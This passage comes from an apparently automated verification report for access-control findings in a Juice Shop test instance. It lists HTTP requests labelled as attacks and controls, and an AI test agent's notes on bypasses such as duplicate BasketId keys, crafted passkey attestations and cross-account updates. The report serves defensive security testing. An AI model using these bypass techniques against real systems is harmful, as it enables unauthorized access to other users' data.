| 3 | `GET /rest/basket` | account-1 | 500, 2425 bytes |
| 5 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| **6** | `GET /rest/basket/2` | account-1 | 200, 2015 bytes |
| 7 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **8** | `GET /rest/basket/3` | account-2 | 200, 793 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-070-b798aa154918c313-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 6** (owner reads its record) · `GET /rest/basket/2` as account-1 → 200, 2015 bytes

```http
GET /rest/basket/2 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 2
/data/UserId: 2
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 4
/data/Products/1/id: 1
/data/Products/1/BasketItem/id: 9
/data/Products/2/id: 2
```

**Step 8** · `GET /rest/basket/3` as account-2 → 200, 793 bytes

```http
GET /rest/basket/3 HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 3
/data/UserId: 3
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 5
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-27T21:14:58.831Z"
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/coupon/:coupon` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The finding requires PUT /rest/basket/:id/coupon/:coupon using another account's basket id.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/coupon/:coupon

the agent said: "account-1 can set a coupon on account-2's basket by calling PUT /rest/basket/:id/coupon/:coupon with account-2's basket id, since applyCoupon does not check basket ownership."
```

</details>

Cross-run key `routes/coupon.ts|CWE-639` · files: `evidence/T-070-b798aa154918c313-poc.har`, `evidence/T-070-b798aa154918c313-basket-coupon-update-lacks-ownership-check-on-basket-id-h…`

<a id="t-063"></a>
#### 🟦 T-063 · IDOR / broken object-level authorization — server.ts:456

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-28 00:01 CET | [F-063](../assessment/appsec-assessment-juice-shop-standard.html#t-063) |

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** the owner created its own test resource with POST /api/BasketItems, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /api/BasketItems` | account-1 | 401, 30 bytes |
| 4 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 5 | `GET /rest/basket/2` | account-1 | 200, 1387 bytes |
| 6 | `POST /api/BasketItems` | account-1 | 500, 1674 bytes |
| 8 | `POST /api/BasketItems` | account-1 | 500, 1674 bytes |
| **10** | `POST /api/BasketItems` | account-1 | 200, 155 bytes |
| **11** | `GET /api/BasketItems/10` | account-1 | 200, 155 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-063-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 10** (owner creates the record) · `POST /api/BasketItems` as account-1 → 200, 155 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"ProductId":2,"BasketId":2,"quantity":1,"note":"vrfc1407da2"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":10,"ProductId":2,"BasketId":2,"quantity":1,"updatedAt":"2026-12-27T23:01:28.398Z","createdAt":"2026-12-27T23:01:28.398Z"}}
```

**Normal request · step 11** (owner reads its record) · `GET /api/BasketItems/10` as account-1 → 200, 155 bytes

```http
GET /api/BasketItems/10 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"ProductId":2,"BasketId":2,"id":10,"quantity":1,"createdAt":"2026-12-27T23:01:28.398Z","updatedAt":"2026-12-27T23:01:28.398Z"}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/BasketItems/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 7 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/BasketItems/:id

the agent said: "PUT /api/BasketItems/:id lacks ownership check, allowing account-2 to modify account-1's basket item by id"
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-063-poc.har`, `evidence/T-063-idor-broken-object-level-authorization-http-1.png` · [test details](#details-t-063)

<a id="t-060"></a>
#### 🟦 T-060 · Basket ownership check bypass — routes/basketItems.ts:37

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2026-12-28 00:03 CET | [F-060](../assessment/appsec-assessment-juice-shop-standard.html#t-060) |

Runtime test: no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send. A new run may get further.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send.

Cross-run key `routes/basketitems.ts|CWE-639` · [test details](#details-t-060)

<a id="t-018"></a>
#### 🟦 T-018 · Passkey registration overwrites another user's — routes/passkey.ts:142

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-28 00:10 CET | [F-018](../assessment/appsec-assessment-juice-shop-standard.html#t-018) |

Runtime test: no result. Agent's assessment: The finding requires POSTing a crafted WebAuthn attestation to /rest/passkey/register-verify with a chosen credentialID matching a victim's existing passkey, so that the ceremony's cryptographic signature verifies against a legitimate auth….

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/passkey/register-verify` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The finding requires POSTing a crafted WebAuthn attestation to /rest/passkey/register-verify with a chosen credentialID matching a victim's existing passkey, so that the ceremony's cryptographic signature verifies again….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/passkey/register-verify

the agent said: "register-verify overwrites an existing passkey's publicKey by credentialID without checking ownership, letting account-1 take over account-2's credential"
```

</details>

Cross-run key `routes/passkey.ts|CWE-639` · [test details](#details-t-018)

<a id="t-074"></a>
#### 🟦 T-074 · Any authenticated user can list all user accounts — server.ts:393

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-862 · access control | needs-attention | 2026-12-28 00:13 CET | [F-074](../assessment/appsec-assessment-juice-shop-standard.html#t-074) |

Runtime test: no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

**What the test showed:** Missing authorization not confirmed, although account-1 gets the same answer from GET /api/Users as the privileged account admin-1.

- ✓ **Access shown:** account-1 got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** without login: 401 (step 5), so the resource is not open to everyone.
- ✓ **Rule:** Only a privileged account may use the function. Source: assumed by the Verifier for finding T-074; no rule was declared for the request.

Inconclusive: the access is shown, but the verdict is not a confirmation.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /api/Users` | admin-1 | 200, 6929 bytes |
| **3** | `GET /api/Users` | account-1 | 200, 6929 bytes |
| **4** | `GET /api/Users` | account-2 | 200, 6929 bytes |
| **5** | `GET /api/Users` | anonymous | 401, 972 bytes |
| **6** | `GET /api/vrf515d92287902f8c1` | anonymous | 500, 2448 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-074-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the outcome role of step 3, since the verdict is inconclusive; shown as an attack; the excerpt of step 3, whose answer is withheld or not kept; the outcome role of step 4, since the verdict is inconclusive; shown as an attack; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 5, which is not an exact quote from its recorded answer; the excerpt of step 6, whose answer is withheld or not kept.

```text
Test agent's account: A normal authenticated user (account-1 or account-2) calling GET /api/Users gets the identical response an admin gets, while unauthenticated access is rejected. This confirms the endpoint has no role check and leaks the full user list to any logged-in user.
```

**Control · step 2** · `GET /api/Users` as admin-1 → 200, 6929 bytes

```text
Test agent: Admin reads GET /api/Users
```

```http
GET /api/Users HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /api/Users` as account-1 → 200, 6929 bytes

```text
Test agent: Normal user account-1 reads GET /api/Users and gets the same result as admin
```

```http
GET /api/Users HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 4** · `GET /api/Users` as account-2 → 200, 6929 bytes

```text
Test agent: Normal user account-2 reads GET /api/Users and gets the same result as admin
```

```http
GET /api/Users HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 5** · `GET /api/Users` as anonymous → 401, 972 bytes

```text
Test agent: Unauthenticated request to GET /api/Users is rejected
```

```http
GET /api/Users HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8
```

**Control · step 6** · `GET /api/vrf515d92287902f8c1` as anonymous → 500, 2448 bytes

```text
Test agent: Random sibling path returns a different error, ruling out a fixed-size generic response
```

```http
GET /api/vrf515d92287902f8c1 HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Users` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Users
Responses  crafted 200, 6929 B · 401, 972 B · 500, 2448 B

the agent said: "A normal authenticated user can call GET /api/Users and receive the same full user list a privileged admin would see, since the route has no role check."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-074-exchanges.json`, `evidence/T-074-poc.har`, `evidence/T-074-any-authenticated-user-can-list-all-user-accounts-http-1.png`, `evidence/T-074-any-authenticated-user-can-list-all-user-accounts-http-2.png` · [test details](#details-t-074)

<a id="t-082"></a>
#### 🟦 T-082 · User list exposed to any authenticated caller — server.ts:638

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-862 · access control | needs-attention | 2026-12-28 00:16 CET | [F-082](../assessment/appsec-assessment-juice-shop-standard.html#t-082) |

Runtime test: no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

**What the test showed:** Missing authorization not confirmed, although account-1 gets the same answer from GET /rest/user/authentication-details as the privileged account admin-1.

- ✓ **Access shown:** account-1 got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** without login: 401 (step 5), so the resource is not open to everyone.
- ✓ **Rule:** Only a privileged account may use the function. Source: assumed by the Verifier for finding T-082; no rule was declared for the request.

Inconclusive: the access is shown, but the verdict is not a confirmation.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/user/authentication-details` | admin-1 | 200, 8971 bytes |
| **3** | `GET /rest/user/authentication-details` | account-1 | 200, 8971 bytes |
| **4** | `GET /rest/user/authentication-details` | account-2 | 200, 8971 bytes |
| **5** | `GET /rest/user/authentication-details` | anonymous | 401, 972 bytes |
| **6** | `GET /rest/user/vrf255c0437cbbc59b3` | anonymous | 500, 2460 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-082-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the excerpt of step 3, whose answer is withheld or not kept; the outcome role of step 4, since the verdict is inconclusive; shown as an attack; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 6, whose answer is withheld or not kept; mark 1, which is not in the answer shown of step 5.

```text
Test agent's account: Any authenticated user, not just admins, can call GET /rest/user/authentication-details and receives the exact same response as the admin account, while the same call without credentials is rejected. This confirms the endpoint lacks a role check and leaks the privileged user list to any logged-in account.
```

**Normal request · step 2** · `GET /rest/user/authentication-details` as admin-1 → 200, 8971 bytes

```text
Test agent: Admin account reads the endpoint
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /rest/user/authentication-details` as account-1 → 200, 8971 bytes

```text
Test agent: Normal account-1 reads the same endpoint
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 4** · `GET /rest/user/authentication-details` as account-2 → 200, 8971 bytes

```text
Test agent: Normal account-2 reads the same endpoint and gets the identical response
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 5** · `GET /rest/user/authentication-details` as anonymous → 401, 972 bytes

```text
Test agent: Same request without credentials is rejected
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

HTTP/1.1 401 Unauthorized
```

**Control · step 6** · `GET /rest/user/vrf255c0437cbbc59b3` as anonymous → 500, 2460 bytes

```text
Test agent: Unrelated random path next to it does not behave the same way
```

```http
GET /rest/user/vrf255c0437cbbc59b3 HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/user/authentication-details` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/user/authentication-details
Responses  crafted 200, 8971 B · 401, 972 B · 500, 2460 B

the agent said: "Any authenticated normal user can call GET /rest/user/authentication-details and receive the same full user list that only admins should see."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-082-exchanges.json`, `evidence/T-082-poc.har`, `evidence/T-082-user-list-exposed-to-any-authenticated-caller-http-1.png`, `evidence/T-082-user-list-exposed-to-any-authenticated-caller-http-2.png` · [test details](#details-t-082)

<a id="t-080"></a>
#### 🟦 T-080 · Address update route lacks ownership check — server.ts:480

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2026-12-28 00:19 CET | [F-080](../assessment/appsec-assessment-juice-shop-standard.html#t-080) |

Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`
- **Deviation:** the owner created its own test resource with POST /api/Addresss, a route the assessment names for this resource outside this finding (VER-043).

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /api/Addresss` | account-1 | 201, 256 bytes |
| 3 | `GET /api/Addresss/7` | account-1 | 200, 256 bytes |
| 4 | `PUT /api/Addresss/7` | account-2 | 200, 256 bytes |
| 5 | `GET /api/Addresss/7` | account-1 | 400, 56 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Addresss/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses. Request entries without a recorded response: 1.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. Agent stuck: it kept repeating a step it had already taken.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Addresss/:id

the agent said: "PUT /api/Addresss/:id lacks ownership check: account-1 can overwrite account-2's address record by id, demonstrated via owner marker write/read-back then cross-account overwrite."
verdict not accepted: cite the owner's read after the change
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-080-poc.har`, `evidence/T-080-address-update-route-lacks-ownership-check-http-1.png` · [test details](#details-t-080)

<a id="t-133"></a>
#### 🟦 T-133 · Basket ownership check and save use different — routes/basketItems.ts:42

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-639 · access control | needs-attention | 2026-12-28 00:06 CET | [F-133](../assessment/appsec-assessment-juice-shop-standard.html#t-133) |

Runtime test: no result. Agent's assessment: The finding requires sending a raw JSON body with duplicate 'BasketId' keys so the ownership check (reading the first value) and the save (reading the last value) diverge.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 5 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 6 | `GET /api/BasketItems` | account-1 | 200, 1300 bytes |
| 8 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **10** | `POST /api/BasketItems` | account-1 | 401, 30 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-133-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 10** (owner creates the record) · `POST /api/BasketItems` as account-1 → 401, 30 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"ProductId":1,"BasketId":"1","quantity":1,"marker":"vrfaef39eeb2f81be08"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

{'error' : 'Invalid BasketId'}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/BasketItems` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The finding requires sending a raw JSON body with duplicate 'BasketId' keys so the ownership check (reading the first value) and the save (reading the last value) diverge.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/BasketItems

the agent said: "Ownership check reads first BasketId key but save uses last; account-1 can add item to account-2's basket by duplicating BasketId keys in POST /api/BasketItems."
```

</details>

Cross-run key `routes/basketitems.ts|CWE-639` · files: `evidence/T-133-poc.har`, `evidence/T-133-basket-ownership-check-and-save-use-different-http-1.png` · [test details](#details-t-133)

<a id="t-131"></a>
#### 🟦 T-131 · Product creation lacks an administrative role check — server.ts:399

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-285 · access control | clear | 2026-12-28 00:25 CET | [F-131](../assessment/appsec-assessment-juice-shop-standard.html#t-131) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: declare an access-control plan using an operator-supplied test resource.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **8** | `POST /api/Products` | anonymous | 401, 972 bytes |
| **11** | `POST /api/Products` | account-1 | 201, 254 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-131-482e7e65f574f5f9-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 11, which is not an exact quote from its recorded answer; mark 1, which is not in the answer shown of step 11.

```text
Test agent's account: An authenticated but non-admin customer account (account-1) was able to POST to /api/Products and create a new catalogue product, something only an administrator should be permitted to do. The route only requires a valid login token (isAuthorized), with no role/admin check.
```

**Control · step 8** · `POST /api/Products` as anonymous → 401, 972 bytes

```text
Test agent: Unauthenticated POST to /api/Products
```

```http
POST /api/Products HTTP/1.1

{"name":"vrff52157c4-product-anon","price":1,"description":"vrff52157c4"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

401 UnauthorizedError: No Authorization header was found
```

**Attack · step 11** · `POST /api/Products` as account-1 → 201, 254 bytes

```text
Test agent: Authenticated non-admin customer POST to /api/Products
```

```http
POST /api/Products HTTP/1.1

{"name":"vrff52157c4-product","price":1,"description":"vrff52157c4"}

HTTP/1.1 201 Created
location: /api/Products/58
content-type: application/json; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: declare an access-control plan using an operator-supplied test resource.

Cross-run key `server.ts|CWE-285` · files: `evidence/T-131-482e7e65f574f5f9-poc.har`, `evidence/T-131-482e7e65f574f5f9-product-creation-lacks-an-administrative-role-check-http-…` · [test details](#details-t-131)

<a id="t-119"></a>
#### 🟦 T-119 · Order data matched by lossy masked email — routes/dataExport.ts:33

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-639 · access control | needs-attention | 2026-12-28 00:34 CET | [F-119](../assessment/appsec-assessment-juice-shop-standard.html#t-119) |

Runtime test: no result. Not possible: the input is the Authorization header, and the Verifier sends no custom headers.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Not possible: the input is the Authorization header, and the Verifier sends no custom headers.

Cross-run key `routes/dataexport.ts|CWE-639` · [test details](#details-t-119)

<a id="t-135"></a>
#### 🟦 T-135 · Order tracking returns any order by id — routes/trackOrder.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-639 · access control | clear | 2026-12-28 00:36 CET | [F-135](../assessment/appsec-assessment-juice-shop-standard.html#t-135) |

Runtime test: no result. Agent's assessment: Both account-1 and account-2 currently have zero orders (order-history empty for both), so no order id belonging to either account exists to test the cross-identity-contrast proof required for this access-control finding.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **4** | `GET /rest/order-history` | account-1 | 200, 30 bytes |
| **5** | `GET /rest/order-history` | account-2 | 200, 30 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-135-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 4** (owner reads its record) · `GET /rest/order-history` as account-1 → 200, 30 bytes

```http
GET /rest/order-history HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 5** (another account reads the owner's record) · `GET /rest/order-history` as account-2 → 200, 30 bytes

```text
Compared with the normal request in step 4: same status 200, the identical answer, compared in code over the whole body.
```

```http
GET /rest/order-history HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/track-order/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: Both account-1 and account-2 currently have zero orders (order-history empty for both), so no order id belonging to either account exists to test the cross-identity-contrast proof required for this access-control findin….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id

the agent said: "Order tracking returns any order by id without ownership check; account-2's order should be visible to account-1 and unauthenticated, but not vice versa for account-1's own order."
```

</details>

Cross-run key `routes/trackorder.ts|CWE-639` · files: `evidence/T-135-poc.har`, `evidence/T-135-order-tracking-returns-any-order-by-id-http-1.png` · [test details](#details-t-135)

<a id="t-136"></a>
#### 🟦 T-136 · Recycle records are readable by id without an owner check — server.ts:418

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-639 · access control | clear | 2026-12-28 00:38 CET | [F-136](../assessment/appsec-assessment-juice-shop-standard.html#t-136) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite the owner's answered write that carries the marker.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** the owner created its own test resource with POST /api/Recycles, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /api/Recycles` | account-1 | 201, 187 bytes |
| **3** | `GET /api/Recycles/10` | account-1 | 200, 189 bytes |
| **4** | `GET /api/Recycles/10` | anonymous | 200, 189 bytes |
| **5** | `GET /api/Recycles/10` | account-2 | 200, 189 bytes |
| 9 | `POST /api/Recycles` | account-1 | 201, 187 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-136-71381cbd2abc8a06-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, which is not an exact quote from its recorded answer; the excerpt of step 4, which is not an exact quote from its recorded answer; the excerpt of step 5, which is not an exact quote from its recorded answer; mark 1, which is not in the answer shown of step 4; mark 2, which is not in the answer shown of step 5.

```text
Test agent's account: A recycle record created by account-1 is readable in full by an unauthenticated caller and by account-2 without any ownership check, confirming CWE-639 broken object-level authorization on GET /api/Recycles/:id.
```

**Normal request · step 3** · `GET /api/Recycles/10` as account-1 → 200, 189 bytes

```text
Test agent: Owner (account-1) reads its own recycle record
```

```http
GET /api/Recycles/10 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 4** · `GET /api/Recycles/10` as anonymous → 200, 189 bytes

```text
Test agent: Unauthenticated caller reads the same record id with no credentials
```

```http
GET /api/Recycles/10 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 5** · `GET /api/Recycles/10` as account-2 → 200, 189 bytes

```text
Test agent: A different account (account-2) reads the same record id
```

```http
GET /api/Recycles/10 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Recycles/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: cite the owner's answered write that carries the marker.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Recycles/:id

the agent said: "A recycle record is readable by id without an owner check, so an unauthenticated caller or another account can read account-1's own recycle record."
verdict not accepted: the owner's read does not show the marker
